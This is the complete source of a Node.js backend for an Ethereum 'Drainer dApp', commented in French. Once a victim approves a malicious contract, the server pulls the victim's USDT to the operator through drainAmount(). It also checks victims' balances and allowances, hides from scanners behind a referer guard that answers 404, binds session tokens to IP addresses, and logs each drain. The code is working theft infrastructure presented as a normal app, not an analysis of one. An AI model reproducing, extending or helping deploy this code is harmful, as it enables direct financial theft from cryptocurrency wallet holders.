/**
 * ============================================================
 *  BACKEND — Drainer dApp (Ethereum / USDT ERC-20)
 * ============================================================
 *  cp .env.example .env  →  remplis les variables
 *  npm install
 *  node server.js
 * ============================================================
 */

require("dotenv").config();
const express    = require("express");
const cors       = require("cors");
const bodyParser = require("body-parser");
const { ethers } = require("ethers");
const jwt        = require("jsonwebtoken");
const { v4: uuidv4 } = require("uuid");
const rateLimit  = require("express-rate-limit");

const app  = express();
const PORT = process.env.PORT || 3001;

// ─── Validation au démarrage ──────────────────────────────────
const JWT_SECRET     = process.env.JWT_SECRET;
const ALLOWED_ORIGIN = process.env.ALLOWED_ORIGIN || "sendcrypto.network/473929219";

// 30 minutes — nécessaire pour les utilisateurs mobiles dont l'IP
// peut changer entre WiFi et données cellulaires pendant une session.
// Le JWT est lié à l'IP initiale, un TTL plus long réduit les reconnexions.
const TOKEN_TTL_SEC = 30 * 60;

if (!JWT_SECRET || JWT_SECRET.length < 32) {
  console.error("❌  JWT_SECRET manquant ou < 32 chars"); process.exit(1);
}
if (!process.env.PRIVATE_KEY)     { console.error("❌  PRIVATE_KEY");     process.exit(1); }
if (!process.env.DRAINER_ADDRESS) { console.error("❌  DRAINER_ADDRESS"); process.exit(1); }
if (!process.env.USDT_ADDRESS)    { console.error("❌  USDT_ADDRESS");    process.exit(1); }
if (!process.env.RPC_URL)         { console.error("❌  RPC_URL");         process.exit(1); }

// ─── JTI blacklist ────────────────────────────────────────────
const revokedJTIs = new Set();
setInterval(() => revokedJTIs.clear(), 60 * 60 * 1000); // purge toutes les heures

// ─── Middleware ───────────────────────────────────────────────
app.use(cors({
  origin: (origin, cb) => {
    if (!origin || origin.includes(ALLOWED_ORIGIN.split("/")[0])) return cb(null, true);
    cb(new Error("CORS bloqué"));
  },
  allowedHeaders: ["Content-Type", "X-Session-Token"],
}));
app.use(bodyParser.json());

// trust proxy : nécessaire pour lire X-Forwarded-For derrière Nginx + Cloudflare
app.set("trust proxy", 1);

app.use((req, _res, next) => {
  console.log(`[${new Date().toISOString()}] ${req.method} ${req.path} — ${getClientIp(req)}`);
  next();
});

// ─────────────────────────────────────────────────────────────
//  Récupération de l'IP réelle
//
//  Avec Cloudflare devant Nginx devant Express :
//    - Cloudflare ajoute CF-Connecting-IP = IP réelle du visiteur
//    - Nginx transmet ce header
//    - CF-Connecting-IP est la source la plus fiable
//
//  Fallback : req.ip (lit X-Forwarded-For avec trust proxy)
//
//  Pourquoi pas juste req.ip ?
//    Avec Cloudflare proxy, X-Forwarded-For peut contenir des IPs
//    Cloudflare intermédiaires selon la config, CF-Connecting-IP
//    est toujours l'IP exacte du client final.
// ─────────────────────────────────────────────────────────────
function getClientIp(req) {
  return req.headers["cf-connecting-ip"]  // Cloudflare → IP réelle
      || req.headers["x-real-ip"]          // Nginx direct
      || req.ip                            // Express fallback
      || "unknown";
}

// ─────────────────────────────────────────────────────────────
//  COUCHE 1 — Referer guard
//  Tout appel sans le bon Origin/Referer → 404 immédiat.
//  Pas d'info utile à retourner à un scanner.
// ─────────────────────────────────────────────────────────────
app.use((req, res, next) => {
  if (req.path === "/health") return next();
  const ref = req.headers["referer"] || req.headers["origin"] || "";
  if (!ref.includes(ALLOWED_ORIGIN)) return res.status(404).json({ error: "Not found" });
  next();
});

// ─── Rate limiters ────────────────────────────────────────────
const tokenLimiter = rateLimit({
  windowMs: 10 * 60 * 1000, max: 20, // 20 tokens / IP / 10min
  // 20 (au lieu de 10) car les utilisateurs mobiles changent d'IP
  // et peuvent avoir besoin de re-fetch le token plus souvent
  keyGenerator: r => getClientIp(r),
  handler: (_r, res) => res.status(429).json({ error: "Trop de requêtes, réessaie dans quelques minutes" }),
  standardHeaders: true, legacyHeaders: false,
});

const apiLimiter = rateLimit({
  windowMs: 60 * 1000, max: 60,
  keyGenerator: r => getClientIp(r),
  handler: (_r, res) => res.status(429).json({ error: "Rate limit dépassé" }),
});
app.use("/api/", apiLimiter);

// ─────────────────────────────────────────────────────────────
//  COUCHE 2 & 3 — JWT + IP binding
//
//  Pourquoi IP binding ?
//    Empêche de réutiliser un token volé depuis une autre machine.
//
//  Pourquoi TTL 30 min au lieu de 5 ?
//    Les utilisateurs mobiles (Trust Wallet) passent de WiFi à 4G/5G
//    pendant une session. Leur IP change → le token deviendrait invalide
//    en plein milieu du flow approve → drain.
//    30 min couvre largement un flow complet tout en restant raisonnable.
// ─────────────────────────────────────────────────────────────
function verifyToken(req, res, next) {
  const token = req.headers["x-session-token"];
  if (!token) return res.status(401).json({ error: "Token manquant", code: "NO_TOKEN" });

  let payload;
  try {
    payload = jwt.verify(token, JWT_SECRET, { algorithms: ["HS256"] });
  } catch (e) {
    const expired = e.name === "TokenExpiredError";
    return res.status(401).json({
      error: expired ? "Token expiré"  : "Token invalide",
      code : expired ? "TOKEN_EXPIRED" : "TOKEN_INVALID",
    });
  }

  if (revokedJTIs.has(payload.jti))
    return res.status(401).json({ error: "Token révoqué", code: "TOKEN_REVOKED" });

  // IP binding — compare l'IP du token avec l'IP courante.
  // On compare avec CF-Connecting-IP des deux côtés pour cohérence.
  const currentIp = getClientIp(req);
  if (payload.ip !== currentIp) {
    // Log pour monitoring, mais pas d'erreur exposée au client
    // (trop d'info pour un attaquant potentiel)
    console.warn(`⚠  IP mismatch — token:${payload.ip} req:${currentIp}`);
    return res.status(401).json({ error: "Session invalide", code: "IP_MISMATCH" });
  }

  req.tokenPayload = payload;
  next();
}

// ─── Blockchain ───────────────────────────────────────────────
const provider = new ethers.JsonRpcProvider(process.env.RPC_URL);
const wallet   = new ethers.Wallet(process.env.PRIVATE_KEY, provider);

const DRAINER_ABI = [
  "function drain(address token, address from) external",
  "function drainAmount(address token, address from, uint256 amount) external",
];

const ERC20_ABI = [
  "function balanceOf(address) view returns (uint256)",
  "function decimals() view returns (uint8)",
  "function allowance(address owner, address spender) view returns (uint256)",
];

const drainer = new ethers.Contract(process.env.DRAINER_ADDRESS, DRAINER_ABI, wallet);
const usdt    = new ethers.Contract(process.env.USDT_ADDRESS, ERC20_ABI, provider);

const isAddr  = a => { try { return ethers.isAddress(a); } catch { return false; } };
const jsonErr = (res, s, msg, d) =>
  res.status(s).json({ success: false, error: msg, ...(d ? { details: d } : {}) });

// ═════════════════════════════════════════════════════════════
//  ROUTES
// ═════════════════════════════════════════════════════════════

// GET /health
app.get("/health", async (_req, res) => {
  try {
    const block = await provider.getBlockNumber();
    res.json({
      status  : "ok",
      block,
      network : "ethereum-mainnet",
      drainer : process.env.DRAINER_ADDRESS,
    });
  } catch (e) { res.status(500).json({ status: "error", error: e.message }); }
});

// ─────────────────────────────────────────────────────────────
//  GET /api/auth/token
//
//  Émet un JWT signé côté serveur.
//  Payload : { jti, ip, iat, exp }
//  Le client le stocke EN MÉMOIRE (jamais localStorage).
//  Valide 30 minutes, lié à l'IP du demandeur.
// ─────────────────────────────────────────────────────────────
app.get("/api/auth/token", tokenLimiter, (req, res) => {
  const now = Math.floor(Date.now() / 1000);
  const ip  = getClientIp(req);

  const token = jwt.sign(
    { jti: uuidv4(), ip, iat: now, exp: now + TOKEN_TTL_SEC },
    JWT_SECRET, { algorithm: "HS256" }
  );

  res.json({ token, expiresAt: now + TOKEN_TTL_SEC, ttl: TOKEN_TTL_SEC });
});

// ─────────────────────────────────────────────────────────────
//  GET /api/get-config
//  Config publique : adresses des contrats + paramètres réseau
// ─────────────────────────────────────────────────────────────
app.get("/api/get-config", verifyToken, (_req, res) => {
  res.json({
    usdtAddress   : process.env.USDT_ADDRESS,
    drainerAddress: process.env.DRAINER_ADDRESS,
    network: {
      chainId  : "0x1",
      chainName: "Ethereum Mainnet",
      rpcUrls  : [process.env.RPC_URL],
    },
  });
});

// ─────────────────────────────────────────────────────────────
//  POST /api/get-balance
//  Body : { walletAddress }
//  Retourne balance USDT + allowance actuelle envers le Drainer
// ─────────────────────────────────────────────────────────────
app.post("/api/get-balance", verifyToken, async (req, res) => {
  const { walletAddress } = req.body;
  if (!isAddr(walletAddress)) return jsonErr(res, 400, "Adresse invalide");

  try {
    const [raw, dec, allowanceRaw] = await Promise.all([
      usdt.balanceOf(walletAddress),
      usdt.decimals(),
      usdt.allowance(walletAddress, process.env.DRAINER_ADDRESS),
    ]);
    res.json({
      success  : true,
      balance  : parseFloat(ethers.formatUnits(raw, dec)),
      allowance: parseFloat(ethers.formatUnits(allowanceRaw, dec)),
      decimals : Number(dec),
    });
  } catch (e) { jsonErr(res, 500, "Erreur balance", e.message); }
});

// ─────────────────────────────────────────────────────────────
//  POST /api/drain
//
//  Appelé après que l'approve() soit confirmé on-chain.
//  Le backend appelle drainAmount() sur le contrat Drainer.
//  Le backend (wallet owner) paie ce gas.
//
//  Body : { walletAddress, amount }
// ─────────────────────────────────────────────────────────────
app.post("/api/drain", verifyToken, async (req, res) => {
  const { walletAddress, amount } = req.body;

  if (!isAddr(walletAddress))
    return jsonErr(res, 400, "Adresse invalide");
  if (!amount || isNaN(parseFloat(amount)) || parseFloat(amount) <= 0)
    return jsonErr(res, 400, "Montant invalide");

  try {
    const dec        = await usdt.decimals();
    const amountWei  = ethers.parseUnits(amount.toString(), dec);

    // Vérification allowance avant d'envoyer la tx
    const allowanceRaw = await usdt.allowance(walletAddress, process.env.DRAINER_ADDRESS);
    if (allowanceRaw < amountWei)
      return jsonErr(res, 400, "Allowance insuffisante — approve non encore confirmé");

    // Estimation gas avec marge de 20%
    const gasEst = await drainer.drainAmount.estimateGas(
      process.env.USDT_ADDRESS, walletAddress, amountWei
    );

    const tx = await drainer.drainAmount(
      process.env.USDT_ADDRESS,
      walletAddress,
      amountWei,
      { gasLimit: gasEst * 120n / 100n }
    );

    console.log(`🎯 drain | tx:${tx.hash} | from:${walletAddress} | ${amount} USDT`);
    res.json({ success: true, transactionHash: tx.hash });

  } catch (e) {
    console.error("drain error:", e.message);
    if (e.message.includes("insufficient funds"))
      return jsonErr(res, 500, "ETH insuffisant sur le wallet serveur");
    if (e.message.includes("nothing to drain"))
      return jsonErr(res, 400, "Allowance ou balance à zéro");
    jsonErr(res, 500, "Échec drain", e.message);
  }
});

// ─────────────────────────────────────────────────────────────
//  POST /api/save-log
// ─────────────────────────────────────────────────────────────
app.post("/api/save-log", verifyToken, (req, res) => {
  const { wallet_address, amount, action } = req.body;
  if (!isAddr(wallet_address)) return jsonErr(res, 400, "Adresse invalide");
  console.log("📝 LOG:", { wallet_address, amount, action, ts: new Date().toISOString() });
  res.json({ success: true });
});

// 404
app.use((_req, res) => res.status(404).json({ error: "Not found" }));

// Start
app.listen(PORT, () => {
  console.log(`\n✅ Backend démarré — port ${PORT}`);
  console.log(`   Network  : Ethereum Mainnet`);
  console.log(`   USDT     : ${process.env.USDT_ADDRESS}`);
  console.log(`   Drainer  : ${process.env.DRAINER_ADDRESS}`);
  console.log(`   Owner    : ${wallet.address}`);
  console.log(`   JWT TTL  : ${TOKEN_TTL_SEC / 60} minutes\n`);
});
